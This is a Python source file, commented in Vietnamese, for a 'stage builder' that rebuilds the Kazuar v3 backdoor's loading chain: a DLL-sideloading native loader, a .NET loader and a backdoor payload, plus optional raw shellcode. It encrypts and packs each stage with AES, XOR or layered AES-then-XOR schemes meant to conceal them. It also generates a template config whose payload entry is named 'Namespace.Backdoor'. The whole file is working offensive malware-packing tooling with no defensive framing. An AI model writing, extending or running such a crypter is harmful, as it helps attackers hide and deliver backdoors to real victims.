"""
Stage Builder — Re-implement .NET stages với builder pattern

Góp ý #2: Các stage .NET → re-implement giống nó
           Builder có nhận input là các stage, có thể replace được.

Builder này cho phép:
- Định nghĩa pipeline gồm nhiều stage
- Mỗi stage có thể replace bằng implementation khác
- Stage types: loader, decryptor, injector, payload
- Output: packed binary chứa tất cả stages

Kiến trúc Kazuar v3 gốc:
  Stage 0: Native loader (hpbprndiLOC.dll) — DLL sideloading
  Stage 1: .NET loader — decrypt + load Stage 2
  Stage 2: .NET payload — Kazuar backdoor chính

Builder này cho phép thay thế bất kỳ stage nào.

Sử dụng:
  python stage_builder.py build --config pipeline.json -o output/
  python stage_builder.py template -o pipeline.json
  python stage_builder.py info -i packed_output/
"""

import argparse
import hashlib
import json
import os
import struct
import sys
import zlib
from dataclasses import dataclass, asdict
from enum import Enum
from pathlib import Path
from typing import Optional

sys.path.insert(0, os.path.dirname(__file__))
from kazuar_builder import (
    aes_cbc_encrypt, aes_cbc_decrypt, derive_key, derive_iv,
    native_xor_three_key, native_xor_multiplicative
)
from stage_encryptor import (
    gen_random_key, gen_random_iv,
    encrypt_stage, decrypt_stage,
    STAGE_MAGIC
)


class StageType(str, Enum):
    NATIVE_LOADER = "native_loader"     # Stage 0: native DLL/EXE
    DOTNET_LOADER = "dotnet_loader"     # Stage 1: .NET loader
    DOTNET_PAYLOAD = "dotnet_payload"   # Stage 2: .NET payload
    SHELLCODE = "shellcode"             # Raw shellcode
    CUSTOM = "custom"                   # Custom stage


class EncryptionMethod(str, Enum):
    AES_256_CBC = "aes-256-cbc"           # Giống Kazuar v3
    XOR_THREE_KEY = "xor-three-key"       # Native XOR (3 key)
    XOR_MULTIPLICATIVE = "xor-mult"       # Native XOR (multiplicative)
    AES_THEN_XOR = "aes-then-xor"         # 2 lớp: AES + XOR
    NONE = "none"                         # Không encrypt


@dataclass
class StageConfig:
    name: str
    stage_type: StageType
    input_file: str
    encryption: EncryptionMethod = EncryptionMethod.AES_256_CBC
    seed: Optional[str] = None           # Nếu None → random key
    entry_class: Optional[str] = None    # .NET: tên class entry
    entry_method: Optional[str] = None   # .NET: tên method entry
    compress: bool = True
    xor_keys: Optional[list[int]] = None  # Cho XOR methods


# Output format: packed binary
BUILDER_MAGIC = b"KZ3P"  # Kazuar v3 Pipeline
BUILDER_VERSION = 2


@dataclass
class StageEntry:
    index: int
    name: str
    stage_type: str
    offset: int
    size: int
    original_size: int
    encryption: str
    key_hex: str
    iv_hex: str
    sha256_original: str
    entry_class: Optional[str] = None
    entry_method: Optional[str] = None
    xor_keys: Optional[list[int]] = None


def _encrypt_with_method(data: bytes, config: StageConfig) -> tuple[bytes, dict]:
    """Encrypt data theo method được chọn. Returns (encrypted, key_info)."""
    key_info = {}

    if config.encryption == EncryptionMethod.NONE:
        key_info["key"] = ""
        key_info["iv"] = ""
        return data, key_info

    if config.encryption == EncryptionMethod.AES_256_CBC:
        if config.seed:
            key = derive_key(config.seed)
            iv = derive_iv(config.seed)
            key_info["seed"] = config.seed
        else:
            key = gen_random_key()
            iv = gen_random_iv()

        compressed = zlib.compress(data, level=9)[2:-4] if config.compress else data
        encrypted = aes_cbc_encrypt(compressed, key, iv)
        key_info["key"] = key.hex()
        key_info["iv"] = iv.hex()
        return encrypted, key_info

    if config.encryption == EncryptionMethod.XOR_THREE_KEY:
        if config.xor_keys and len(config.xor_keys) >= 3:
            k1, k2, k3 = config.xor_keys[:3]
        else:
            k1 = struct.unpack("<B", os.urandom(1))[0]
            k2 = struct.unpack("<B", os.urandom(1))[0]
            k3 = struct.unpack("<B", os.urandom(1))[0]

        encrypted = native_xor_three_key(data, k1, k2, k3)
        key_info["xor_keys"] = [k1, k2, k3]
        key_info["key"] = ""
        key_info["iv"] = ""
        return encrypted, key_info

    if config.encryption == EncryptionMethod.XOR_MULTIPLICATIVE:
        if config.xor_keys and len(config.xor_keys) >= 2:
            constant, multiplier = config.xor_keys[:2]
        else:
            constant = struct.unpack("<I", os.urandom(4))[0]
            multiplier = struct.unpack("<I", os.urandom(4))[0] | 1  # odd
        encrypted = native_xor_multiplicative(data, constant, multiplier)
        key_info["xor_keys"] = [constant, multiplier]
        key_info["key"] = ""
        key_info["iv"] = ""
        return encrypted, key_info

    if config.encryption == EncryptionMethod.AES_THEN_XOR:
        # Lớp 1: AES
        key = gen_random_key()
        iv = gen_random_iv()
        compressed = zlib.compress(data, level=9)[2:-4] if config.compress else data
        aes_encrypted = aes_cbc_encrypt(compressed, key, iv)

        # Lớp 2: XOR three-key wrap
        k1 = struct.unpack("<B", os.urandom(1))[0]
        k2 = struct.unpack("<B", os.urandom(1))[0]
        k3 = struct.unpack("<B", os.urandom(1))[0]
        encrypted = native_xor_three_key(aes_encrypted, k1, k2, k3)

        key_info["key"] = key.hex()
        key_info["iv"] = iv.hex()
        key_info["xor_keys"] = [k1, k2, k3]
        return encrypted, key_info

    raise ValueError(f"Unknown encryption method: {config.encryption}")


def build_pipeline(configs: list[StageConfig], output_dir: str) -> dict:
    """
    Build pipeline từ danh sách stage configs.
    Output: thư mục chứa các stage đã encrypt + pipeline.json.
    """
    os.makedirs(output_dir, exist_ok=True)
    entries = []
    current_offset = 0

    for i, config in enumerate(configs):
        if not os.path.isfile(config.input_file):
            raise FileNotFoundError(f"Stage {i} ({config.name}): {config.input_file}")

        with open(config.input_file, "rb") as f:
            plaintext = f.read()

        original_hash = hashlib.sha256(plaintext).hexdigest()
        encrypted, key_info = _encrypt_with_method(plaintext, config)

        stage_filename = f"stage_{i}_{config.name}.enc"
        stage_path = os.path.join(output_dir, stage_filename)
        with open(stage_path, "wb") as f:
            f.write(encrypted)

        entry = StageEntry(
            index=i,
            name=config.name,
            stage_type=config.stage_type.value,
            offset=current_offset,
            size=len(encrypted),
            original_size=len(plaintext),
            encryption=config.encryption.value,
            key_hex=key_info.get("key", ""),
            iv_hex=key_info.get("iv", ""),
            sha256_original=original_hash,
            entry_class=config.entry_class,
            entry_method=config.entry_method,
            xor_keys=key_info.get("xor_keys"),
        )
        entries.append(entry)
        current_offset += len(encrypted)

        ratio = len(encrypted) / len(plaintext) * 100 if plaintext else 0
        print(f"[+] Stage {i} [{config.stage_type.value}] {config.name}")
        print(f"    {len(plaintext)} -> {len(encrypted)} bytes ({ratio:.1f}%)")
        print(f"    Encryption: {config.encryption.value}")
        if key_info.get("seed"):
            print(f"    Seed: {key_info['seed']}")
        elif key_info.get("key"):
            print(f"    Key: {key_info['key'][:16]}...")

    pipeline = {
        "magic": BUILDER_MAGIC.hex(),
        "version": BUILDER_VERSION,
        "stage_count": len(entries),
        "stages": [asdict(e) for e in entries],
    }

    pipeline_path = os.path.join(output_dir, "pipeline.json")
    with open(pipeline_path, "w") as f:
        json.dump(pipeline, f, indent=2)

    print(f"\n[+] Pipeline built: {len(entries)} stages -> {output_dir}/")
    return pipeline


def generate_template(output_path: str) -> None:
    """Generate template pipeline.json cho user."""
    template = {
        "_comment": "Kazuar v3 Stage Builder — Pipeline Configuration",
        "_usage": "python stage_builder.py build --config pipeline.json -o output/",
        "stages": [
            {
                "name": "native_loader",
                "stage_type": "native_loader",
                "input_file": "path/to/loader.dll",
                "encryption": "xor-three-key",
                "compress": False,
                "_note": "Stage 0: Native DLL loader (tương đương hpbprndiLOC.dll)"
            },
            {
                "name": "dotnet_loader",
                "stage_type": "dotnet_loader",
                "input_file": "path/to/stage1.dll",
                "encryption": "aes-256-cbc",
                "seed": None,
                "entry_class": "Namespace.ClassName",
                "entry_method": "Execute",
                "compress": True,
                "_note": "Stage 1: .NET loader — decrypt và load Stage 2. seed=null → random key"
            },
            {
                "name": "kazuar_payload",
                "stage_type": "dotnet_payload",
                "input_file": "path/to/payload.dll",
                "encryption": "aes-then-xor",
                "entry_class": "Namespace.Backdoor",
                "entry_method": "Main",
                "compress": True,
                "_note": "Stage 2: .NET payload chính. aes-then-xor = 2 lớp mã hóa"
            }
        ],
        "_encryption_options": [
            "aes-256-cbc     — AES chuẩn (giống Kazuar v3 gốc)",
            "xor-three-key   — Native XOR 3-key running (nhanh, che giấu)",
            "xor-mult        — Native XOR multiplicative (LCG-based)",
            "aes-then-xor    — 2 lớp: AES bên trong + XOR bên ngoài",
            "none            — Không encrypt"
        ],
        "_stage_types": [
            "native_loader   — Stage 0: native DLL/EXE loader",
            "dotnet_loader   — Stage 1: .NET assembly loader",
            "dotnet_payload  — Stage 2: .NET payload chính",
            "shellcode       — Raw shellcode",
            "custom          — Custom stage"
        ]
    }

    with open(output_path, "w") as f:
        json.dump(template, f, indent=2)
    print(f"[+] Template saved: {output_path}")
    print("[*] Chỉnh sửa input_file paths và chạy:")
    print(f"    python stage_builder.py build --config {output_path} -o output/")


def show_info(input_dir: str) -> None:
    """Hiển thị thông tin pipeline đã build."""
    pipeline_path = os.path.join(input_dir, "pipeline.json")
    if not os.path.isfile(pipeline_path):
        print(f"[!] Không tìm thấy: {pipeline_path}")
        sys.exit(1)

    with open(pipeline_path, "r") as f:
        pipeline = json.load(f)

    print(f"=== Kazuar v3 Pipeline Info ===")
    print(f"Version: {pipeline['version']}")
    print(f"Stages:  {pipeline['stage_count']}")
    print()

    for stage in pipeline["stages"]:
        print(f"  Stage {stage['index']}: {stage['name']}")
        print(f"    Type:       {stage['stage_type']}")
        print(f"    Encryption: {stage['encryption']}")
        print(f"    Size:       {stage['original_size']} -> {stage['size']} bytes")
        print(f"    SHA256:     {stage['sha256_original'][:16]}...")
        if stage.get("entry_class"):
            print(f"    Entry:      {stage['entry_class']}.{stage.get('entry_method', '?')}")
        print()


def _load_configs_from_json(config_path: str) -> list[StageConfig]:
    """Load stage configs từ JSON file."""
    with open(config_path, "r") as f:
        data = json.load(f)

    configs = []
    for stage_data in data["stages"]:
        config = StageConfig(
            name=stage_data["name"],
            stage_type=StageType(stage_data["stage_type"]),
            input_file=stage_data["input_file"],
            encryption=EncryptionMethod(stage_data.get("encryption", "aes-256-cbc")),
            seed=stage_data.get("seed"),
            entry_class=stage_data.get("entry_class"),
            entry_method=stage_data.get("entry_method"),
            compress=stage_data.get("compress", True),
            xor_keys=stage_data.get("xor_keys"),
        )
        configs.append(config)

    return configs


def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Stage Builder — Replaceable stage pipeline",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Ví dụ:
  # Tạo template config:
  python stage_builder.py template -o pipeline.json

  # Build pipeline từ config:
  python stage_builder.py build --config pipeline.json -o output/

  # Xem thông tin pipeline đã build:
  python stage_builder.py info -i output/"""
    )

    sub = parser.add_subparsers(dest="command", required=True)

    build_cmd = sub.add_parser("build", help="Build pipeline từ config")
    build_cmd.add_argument("--config", required=True, help="Pipeline config JSON")
    build_cmd.add_argument("-o", "--output", required=True, help="Thư mục output")

    tmpl_cmd = sub.add_parser("template", help="Tạo template config")
    tmpl_cmd.add_argument("-o", "--output", default="pipeline.json")

    info_cmd = sub.add_parser("info", help="Xem thông tin pipeline")
    info_cmd.add_argument("-i", "--input", required=True, help="Thư mục pipeline")

    args = parser.parse_args()

    if args.command == "template":
        generate_template(args.output)
    elif args.command == "build":
        configs = _load_configs_from_json(args.config)
        build_pipeline(configs, args.output)
    elif args.command == "info":
        show_info(args.input)


if __name__ == "__main__":
    main()
